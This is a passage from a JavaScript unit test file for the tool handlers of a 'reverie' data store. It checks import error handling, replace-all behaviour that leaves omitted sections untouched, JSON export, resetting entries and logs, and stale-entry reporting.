        data: 'not json!!!',
      });
      expect(result.isError).toBe(true);
    });

    it('returns error for array JSON', async () => {
      const result = await toolHandlers['reverie_import']({
        type: 'entries',
        data: '[1,2,3]',
      });
      expect(result.isError).toBe(true);
    });

    it('replace-all with entries-only file leaves aliases and confirm untouched (#133)', async () => {
      mockAliases.bn = 'project.name';
      mockConfirmKeys['commands.deploy'] = true;
      const { saveAll } = await import('../store');
      (saveAll as any).mockClear();
      const result = await toolHandlers['reverie_import']({
        type: 'all',
        merge: false,
        scope: 'global',   // a replace backs up first (#305 F26), and so resolves its store
        data: JSON.stringify({ entries: { project: { name: 'imported' } } }),
      });
      expect(result.isError).not.toBe(true);
      expect((saveAll as any).mock.calls.length).toBe(1);
      const payload = (saveAll as any).mock.calls[0][0];
      expect(payload.entries).toEqual({ project: { name: 'imported' } });
      // The #133 contract: omitted sections must be ABSENT from the saveAll
      // payload (untouched), not cleared to {}.
      expect('aliases' in payload).toBe(false);
      expect('confirm' in payload).toBe(false);
    });
  });

  describe('reverie_export edge cases', () => {
    it('exports entries as JSON', async () => {
      mockData.foo = 'bar';
      const result = await toolHandlers['reverie_export']({ type: 'entries' });
      const text = result.content[0].text;
      // Should contain JSON
      expect(() => JSON.parse(text)).not.toThrow();
    });

    it('exports empty data', async () => {
      const result = await toolHandlers['reverie_export']({ type: 'entries' });
      const text = result.content[0].text;
      expect(() => JSON.parse(text)).not.toThrow();
    });
  });

  // ── reverie_reset edge cases ──────────────────────────────────────────

  describe('reverie_reset edge cases', () => {
    it('resets entries to empty', async () => {
      mockData.foo = 'bar';
      const result = await toolHandlers['reverie_reset']({ type: 'entries' , scope: 'global' });
      expect(result.content[0].text.toLowerCase()).toContain('reset');
    });

    it('resets all data sections', async () => {
      mockData.foo = 'bar';
      mockAliases.a = 'b';
      mockConfirmKeys.x = true;
      const result = await toolHandlers['reverie_reset']({ type: 'all' , scope: 'global' });
      expect(result.content[0].text.toLowerCase()).toContain('reset');
    });

    it('clears audit log', async () => {
      mockFiles['/mock/audit.jsonl'] = true;
      const result = await toolHandlers['reverie_reset']({ type: 'audit' });
      expect(result.content[0].text.toLowerCase()).toContain('cleared');
    });

    it('clears telemetry log', async () => {
      mockFiles['/mock/telemetry.jsonl'] = true;
      const result = await toolHandlers['reverie_reset']({ type: 'telemetry' });
      expect(result.content[0].text.toLowerCase()).toContain('cleared');
    });
  });

  // ── reverie_stale ─────────────────────────────────────────────────────

  describe('reverie_stale edge cases', () => {
    it('reports no stale entries when all are fresh', async () => {
      mockData.foo = 'bar';
      mockMetaData.foo = Date.now();
      const result = await toolHandlers['reverie_stale']({});
      const text = result.content[0].text;
      expect(text.toLowerCase()).toMatch(/no.*older|no stale|all.*fresh|0 stale/);
    });
  });
});
